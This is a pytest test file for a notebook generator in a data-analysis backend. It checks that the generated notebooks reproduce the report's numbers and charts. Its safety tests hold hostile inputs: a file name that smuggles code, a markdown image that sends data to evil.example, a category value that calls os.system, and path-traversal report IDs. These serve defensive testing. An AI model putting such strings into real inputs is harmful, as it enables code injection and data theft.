"""Tests for backend/tools/notebook_generator.py. The execution tests really run each notebook in a Jupyter kernel."""
import ast
import shutil
from pathlib import Path
from typing import Optional

import nbformat
import pandas as pd
import pytest

import backend.tools.notebook_generator as notebook_generator
from backend.agents.planner import detect_interesting_columns
from backend.tools.correlation_analyzer import analyze_correlations
from backend.tools.missing_value_analyzer import analyze_missing_values
from backend.tools.notebook_generator import generate_notebook
from backend.tools.outlier_analyzer import analyze_outliers
from backend.tools.visualization_analyzer import analyze_visualizations
from backend.utils.file_handler import LoadedFile, load_file
from tests.test_planner import AWKWARD_INPUTS

SAMPLE_DIR = Path(__file__).parent / "sample_data"
SAMPLES = [
    ("shop_orders.csv", "returned"),
    ("hospital.xlsx", "readmitted"),
    ("semicolon_separated.csv", None),
    ("latin1_encoded.csv", None),
    ("survey_with_gaps.csv", None),
    ("weather_ddmm.csv", "storm_warning"),
    ("sales.csv", None),
]
DAYFIRST = {"weather_ddmm.csv": True}


@pytest.fixture(autouse=True)
def reports_in_tmp(tmp_path, monkeypatch):
    monkeypatch.setattr(notebook_generator, "REPORTS_DIR", str(tmp_path))
    return tmp_path


def build(name: str, target: Optional[str] = None, insights=None, report_id: str = "r1"):
    """The notebook for one sample file, made from the same tool results and charts as its report."""
    loaded = load_file((SAMPLE_DIR / name).read_bytes(), name)
    df = loaded.df
    dayfirst = DAYFIRST.get(name)
    results = (analyze_missing_values(df), analyze_correlations(df, target), analyze_outliers(df, target))
    payloads = {r.tool_name: r.payload for r in results if r.success}
    flags = detect_interesting_columns(df, target, date_dayfirst=dayfirst)
    visual = analyze_visualizations(df, payloads, target_column=target, column_flags=flags, date_dayfirst=dayfirst)
    payloads[visual.tool_name] = visual.payload
    return generate_notebook(loaded, name, report_id, payloads, insights=insights, flags=flags, date_dayfirst=dayfirst)


def read(reports: Path, report_id: str = "r1"):
    return nbformat.read(reports / report_id / "notebook.ipynb", as_version=4)


def cell_output(cell) -> str:
    parts = []
    for output in cell.get("outputs", []):
        if output.get("output_type") == "stream":
            parts.append(output["text"])
        elif "text/plain" in output.get("data", {}):
            parts.append(output["data"]["text/plain"])
    return "".join(parts)


# --- running the notebook like a user would ---

@pytest.mark.parametrize("name, target", SAMPLES, ids=[s[0] for s in SAMPLES])
def test_notebook_runs_and_reproduces_the_reports_numbers(name, target, reports_in_tmp):
    nbclient = pytest.importorskip("nbclient", reason="install requirements-dev.txt to run notebooks")
    result = build(name, target)
    assert result.success, result.error

    folder = reports_in_tmp / "r1"
    shutil.copy(SAMPLE_DIR / name, folder / name)  # the user puts the file next to the notebook
    notebook = read(reports_in_tmp)
    nbclient.NotebookClient(notebook, timeout=120, kernel_name="python3", resources={"metadata": {"path": str(folder)}}).execute()

    for check in result.payload["checks"]:
        printed = cell_output(notebook.cells[check["cell"]])
        for expected in check["expect"]:
            assert expected in printed, f"{check['finding']}: expected '{expected}'"


def test_notebook_repeats_placeholders_read_as_missing(reports_in_tmp):
    nbclient = pytest.importorskip("nbclient", reason="install requirements-dev.txt to run notebooks")
    # The user's file has "?" in every 20th delivery_days cell (15 of 300)
    raw = pd.read_csv(SAMPLE_DIR / "shop_orders.csv")
    raw["delivery_days"] = raw["delivery_days"].astype(object)
    raw.loc[raw.index[::20], "delivery_days"] = "?"
    folder = reports_in_tmp / "r1"
    folder.mkdir()
    raw.to_csv(folder / "orders_q.csv", index=False)

    loaded = load_file((folder / "orders_q.csv").read_bytes(), "orders_q.csv")
    results = (analyze_missing_values(loaded.df), analyze_correlations(loaded.df, "returned"), analyze_outliers(loaded.df, "returned"))
    result = generate_notebook(loaded, "orders_q.csv", "r1", {r.tool_name: r.payload for r in results if r.success})
    notebook = read(reports_in_tmp)
    assert "df['delivery_days'] = pd.to_numeric(df['delivery_days'].replace(['?'], np.nan))" in notebook.cells[2].source

    nbclient.NotebookClient(notebook, timeout=120, kernel_name="python3", resources={"metadata": {"path": str(folder)}}).execute()
    checks = {c["finding"]: c["expect"] for c in result.payload["checks"]}
    assert checks["delivery_days & rating"] == ["Pearson -0.7180", "Spearman -0.7158"]
    for check in result.payload["checks"]:
        for expected in check["expect"]:
            assert expected in cell_output(notebook.cells[check["cell"]]), f"{check['finding']}: expected '{expected}'"


def test_notebook_repeats_units_removed_and_converted(reports_in_tmp):
    nbclient = pytest.importorskip("nbclient", reason="install requirements-dev.txt to run notebooks")
    # The user's export writes money with "$", days with a unit, and every 3rd temperature in Fahrenheit
    raw = pd.read_csv(SAMPLE_DIR / "shop_orders.csv")
    raw["order_value"] = "$" + raw["order_value"].map("{:,.2f}".format)
    raw["delivery_days"] = raw["delivery_days"].astype(str) + " days"
    fahrenheit = raw.index % 3 == 0
    raw["outdoor_temp_c"] = [f"{t * 9 / 5 + 32:.1f}F" if f else f"{t}C" for t, f in zip(raw["outdoor_temp_c"], fahrenheit)]
    folder = reports_in_tmp / "r1"
    folder.mkdir()
    raw.to_csv(folder / "orders_units.csv", index=False)

    loaded = load_file((folder / "orders_units.csv").read_bytes(), "orders_units.csv")
    assert loaded.resolve_units("outdoor_temp_c", {"C": "degC", "F": "degF"}) is None  # the planner's answer
    results = (analyze_missing_values(loaded.df), analyze_correlations(loaded.df, "returned"), analyze_outliers(loaded.df, "returned"))
    result = generate_notebook(loaded, "orders_units.csv", "r1", {r.tool_name: r.payload for r in results if r.success})
    notebook = read(reports_in_tmp)
    assert "UNIT_NUMBER = " in notebook.cells[2].source

    nbclient.NotebookClient(notebook, timeout=120, kernel_name="python3", resources={"metadata": {"path": str(folder)}}).execute()
    checks = {c["finding"]: c["expect"] for c in result.payload["checks"]}
    assert checks["delivery_days & rating"] == ["Pearson -0.7206", "Spearman -0.7175"]  # same as the clean file
    for check in result.payload["checks"]:
        for expected in check["expect"]:
            assert expected in cell_output(notebook.cells[check["cell"]]), f"{check['finding']}: expected '{expected}'"


# --- what the notebook contains ---

def test_findings_are_checked_with_report_numbers():
    result = build("shop_orders.csv", "returned")
    checks = {c["finding"]: c["expect"] for c in result.payload["checks"]}
    # 16 detailed checks, 3 "Spotted in your data" cards and the report's 34 charts
    assert (result.payload["findings_checked"], result.payload["charts"]) == (53, 34)
    assert checks["file loads with the same shape"] == ["(300, 18)"]
    assert checks["delivery_days & rating"] == ["Pearson -0.7206", "Spearman -0.7175"]
    assert checks["outliers in basket_items"] == ["normal range -4.0000 to 12.0000; 1 outside"]


def test_file_is_read_with_the_detected_settings(reports_in_tmp):
    build("semicolon_separated.csv", report_id="semi")
    build("latin1_encoded.csv", report_id="latin")
    build("hospital.xlsx", report_id="excel")
    assert "pd.read_csv(FILE, sep=';', encoding='utf-8-sig')" in read(reports_in_tmp, "semi").cells[2].source
    # The loader's encoding guess for this file; the notebook repeats whatever the loader used
    assert "encoding='windows-1252'" in read(reports_in_tmp, "latin").cells[2].source
    assert "pd.read_excel(FILE, sheet_name='admissions')" in read(reports_in_tmp, "excel").cells[2].source


def test_summary_for_the_llm_has_no_server_path():
    result = build("shop_orders.csv", "returned")
    assert result.summary == ("Notebook (notebook.ipynb): loads the file as Strata did, shows the report's 34 chart(s) "
                              "and re-checks 53 finding(s) with short pandas code")


def test_duplicate_column_names_are_read_by_position(reports_in_tmp):
    x = [float(v * 3 % 7) for v in range(60)]
    df = pd.DataFrame({"x": x, "y": [2 * value + v % 3 for v, value in enumerate(x)]})  # related, not a sequence
    df.columns = ["a", "a"]
    loaded = LoadedFile(df=df, file_type="csv", original_columns=["a", "a"], encoding="utf-8", delimiter=",")
    payloads = {"correlation_analyzer": analyze_correlations(df).payload}
    generate_notebook(loaded, "dup.csv", "dup", payloads)
    sources = "".join(c.source for c in read(reports_in_tmp, "dup").cells if c.cell_type == "code")
    assert "df.iloc[:, 0]" in sources and "df.iloc[:, 1]" in sources


# --- safety ---

def test_file_name_cannot_inject_code(reports_in_tmp):
    df = AWKWARD_INPUTS["one_row"]()
    loaded = LoadedFile(df=df, file_type="csv", original_columns=list(df.columns), encoding="utf-8", delimiter=",")
    generate_notebook(loaded, "a.csv'); print('INJECTED'); x=('", "inj", {})
    tree = ast.parse(read(reports_in_tmp, "inj").cells[2].source)
    calls = [n for n in ast.walk(tree) if isinstance(n, ast.Call) and any(isinstance(a, ast.Constant) and a.value == "INJECTED" for a in n.args)]
    assert isinstance(tree.body[0].value, ast.Constant) and calls == []


def test_insights_are_plain_text_and_never_code(reports_in_tmp):
    insight = "North is highest ![x](https://evil.example/t?d=north) see [docs](https://evil.example) <img src=x>"
    build("shop_orders.csv", insights=[insight])
    notebook = read(reports_in_tmp)
    sources = [c.source for c in notebook.cells]
    at = sources.index("## Insights")
    assert (notebook.cells[at + 1].cell_type, sources[at + 1]) == ("markdown", "- North is highest  see docs")
    assert not any("evil.example" in c.source for c in notebook.cells)


def test_each_insight_says_where_its_numbers_are_measured_again(reports_in_tmp):
    from backend.models import Insight
    insight = Insight(number=1, category="relationships", key_finding=True, fact_ids=["C10", "F2"],
                      headline="Orders that take longer to arrive tend to get lower ratings.",
                      detail="delivery_days & rating: Pearson -0.72.")
    build("shop_orders.csv", insights=[insight])
    sources = [c.source for c in read(reports_in_tmp).cells]
    assert ("### 1. Orders that take longer to arrive tend to get lower ratings.\n\n**Key finding.** "
            "delivery_days & rating: Pearson -0.72. *Measured again in Detailed checks: Relationships between columns.*") in sources


def test_suggestions_are_written_as_text(reports_in_tmp):
    from backend.models import Hypothesis, HypothesisResult, ModelSuggestion, Readiness
    suggestions = HypothesisResult(
        hypotheses=[Hypothesis(number=1, statement="Late orders may be returned more often.",
                               how_to_check="Compare above and below the delivery_days median (5).")],
        models=[ModelSuggestion(number=1, class_name="LogisticRegression", display_name="Logistic regression",
                                why="A clear baseline with class weights. [x](https://evil.example)")],
        readiness=Readiness(level="cautions", cautions=["Leave out refund_issued, which copies returned."]),
    )
    result = build_with_suggestions(suggestions)
    assert result.success
    cells = [c.source for c in read(reports_in_tmp).cells]
    assert cells[-2] == ("## What to test next\n\n1. **Late orders may be returned more often.** "
                         "How to check it: Compare above and below the delivery_days median (5).")
    assert cells[-1].startswith("## Models to try\n\n**Before you train a model:**\n- Leave out refund_issued")
    assert "1. **Logistic regression** (scikit-learn `LogisticRegression`): A clear baseline with class weights. x" in cells[-1]
    assert not any("evil.example" in c for c in cells)


def test_no_target_suggestions_say_how_to_get_models(reports_in_tmp):
    from backend.models import HypothesisResult
    build_with_suggestions(HypothesisResult(section="groups", choose_target_hint=True))
    assert read(reports_in_tmp).cells[-1].source == (
        "## Ways to find groups\n\nChoose a column to predict and re-run to get model suggestions.")


def build_with_suggestions(suggestions):
    loaded = load_file((SAMPLE_DIR / "shop_orders.csv").read_bytes(), "shop_orders.csv")
    return generate_notebook(loaded, "shop_orders.csv", "r1", {}, suggestions=suggestions)


def test_unicode_text_is_saved(reports_in_tmp):
    result = build("shop_orders.csv", insights=["Tokyo 東京 orders are highest"])
    assert result.success
    assert any("東京" in c.source for c in read(reports_in_tmp).cells)


# --- the report's charts ---

def chart_cells(notebook):
    return [c for c in notebook.cells if c.cell_type == "code" and c.source.startswith("show_chart(")]


@pytest.mark.parametrize("name, target", SAMPLES, ids=[s[0] for s in SAMPLES])
def test_every_chart_in_the_report_is_in_the_notebook_and_shows_before_running(name, target, reports_in_tmp):
    result = build(name, target)
    loaded = load_file((SAMPLE_DIR / name).read_bytes(), name)
    flags = detect_interesting_columns(loaded.df, target, date_dayfirst=DAYFIRST.get(name))
    tools = (analyze_missing_values(loaded.df), analyze_correlations(loaded.df, target), analyze_outliers(loaded.df, target))
    charts = analyze_visualizations(loaded.df, {t.tool_name: t.payload for t in tools}, target_column=target,
                                    column_flags=flags, date_dayfirst=DAYFIRST.get(name)).payload["charts"]
    assert result.success and charts

    cells = chart_cells(read(reports_in_tmp))
    assert len(cells) == len(charts)  # each chart once
    for chart, cell in zip(charts, cells):
        saved = cell.outputs[0]["data"]["application/vnd.plotly.v1+json"]
        assert saved["data"] == chart["figure"]["data"]  # the report's own figure, not a redrawing
        assert saved["layout"]["title"] == {"text": chart["title"]}


def test_charts_follow_the_insight_that_points_to_them_and_later_ones_link_back(reports_in_tmp):
    from backend.models import Insight
    insights = [
        Insight(number=1, category="target_and_modelling", key_finding=True, fact_ids=["F1"], headline="Storm warnings are rare.",
                detail="14 of 340 rows.", charts=["balance_1", "time_2"]),
        Insight(number=2, category="over_time", fact_ids=["F2"], headline="One row per day.", detail="340 dates.", charts=["time_1", "time_2"]),
    ]
    build("weather_ddmm.csv", "storm_warning", insights=insights)
    sources = [c.source for c in read(reports_in_tmp).cells]
    first, second, more = sources.index("### 1. Storm warnings are rare.\n\n**Key finding.** 14 of 340 rows."), \
        sources.index("### 2. One row per day.\n\n340 dates."), sources.index(next(s for s in sources if s.startswith("## More about your data")))
    titles = [s.split("\n")[0] for s in sources if s.startswith("#### ")]
    assert titles[:3] == ["#### Class balance of storm warning", "#### % of rows where storm warning is 'yes' per week over observed on",
                          "#### Rows per week over observed on"]
    assert first < sources.index("#### Class balance of storm warning\n\nstorm_warning: smallest group 'yes': 4.1% (14 of 340 rows)") < second < more
    assert "*See \"% of rows where storm warning is 'yes' per week over observed on\" with insight 1 above.*" in sources


def test_a_report_without_written_insights_still_has_every_chart(reports_in_tmp):
    build("weather_ddmm.csv", "storm_warning")
    notebook = read(reports_in_tmp)
    assert "## Charts" in [c.source for c in notebook.cells]
    assert len(chart_cells(notebook)) == 8


def test_spotted_in_your_data_is_counted_again(reports_in_tmp):
    result = build("weather_ddmm.csv", "storm_warning")
    expected = {c["finding"]: c["expect"] for c in result.payload["checks"]}
    assert expected["skewed_distribution in rainfall_mm"] == ["(skew 3.69): mean 4.59 vs median 1.00, range 1.00 to 50.00"]
    assert expected["class_imbalance in storm_warning"] == ["minority class 'yes' is 4.1% of rows (14 of 340)"]
    assert expected["date_column in observed_on"] == ["100% of values parse as dates, ranging from 2022-01-01 to 2022-12-06"]
    assert expected["chart time_1"][0].startswith("rows per period: [2, 7, 7")


def test_a_missing_file_gets_a_plain_message(reports_in_tmp):
    nbclient = pytest.importorskip("nbclient", reason="install requirements-dev.txt to run notebooks")
    build("weather_ddmm.csv", "storm_warning")
    notebook = read(reports_in_tmp)
    notebook.cells = notebook.cells[:3]  # the title, the setup, and loading the file (which isn't there)
    client = nbclient.NotebookClient(notebook, timeout=120, kernel_name="python3",
                                     resources={"metadata": {"path": str(reports_in_tmp / "r1")}})
    with pytest.raises(nbclient.exceptions.CellExecutionError, match="Put weather_ddmm.csv in the same folder as this notebook"):
        client.execute()


def test_text_inside_a_chart_cannot_become_code(reports_in_tmp):
    """Category values from the upload end up in chart figures; in the notebook they stay inside one string."""
    df = pd.DataFrame({"city": ["a'''); import os; os.system('x') #", "b\"\"\"", "c"] * 20, "n": range(60)})
    loaded = LoadedFile(df=df, file_type="csv", original_columns=list(df.columns), encoding="utf-8", delimiter=",")
    visual = analyze_visualizations(df, {})
    result = generate_notebook(loaded, "x.csv", "r1", {visual.tool_name: visual.payload})
    assert result.success, result.error
    for cell in chart_cells(read(reports_in_tmp)):
        call = ast.parse(cell.source).body[0].value
        assert isinstance(call, ast.Call) and call.func.id == "show_chart"
        assert all(isinstance(arg, ast.Constant) for arg in call.args)  # only literals: nothing runs from the data


@pytest.mark.parametrize("report_id", ["../escape", "a/b", "", "x" * 65])
def test_report_id_cannot_leave_the_reports_folder(report_id):
    result = build("shop_orders.csv", report_id=report_id)
    assert (result.success, result.error) == (False, "report_id may only contain letters, digits, '-' and '_'")


@pytest.mark.parametrize("make_df", AWKWARD_INPUTS.values(), ids=AWKWARD_INPUTS.keys())
def test_awkward_inputs_produce_a_valid_notebook(make_df):
    df = make_df()
    df.columns = [str(c) for c in df.columns]
    loaded = LoadedFile(df=df, file_type="csv", original_columns=list(df.columns), encoding="utf-8", delimiter=",")
    results = (analyze_missing_values(df), analyze_correlations(df), analyze_outliers(df))
    result = generate_notebook(loaded, "data.csv", "awk", {r.tool_name: r.payload for r in results if r.success})
    assert result.success, result.error
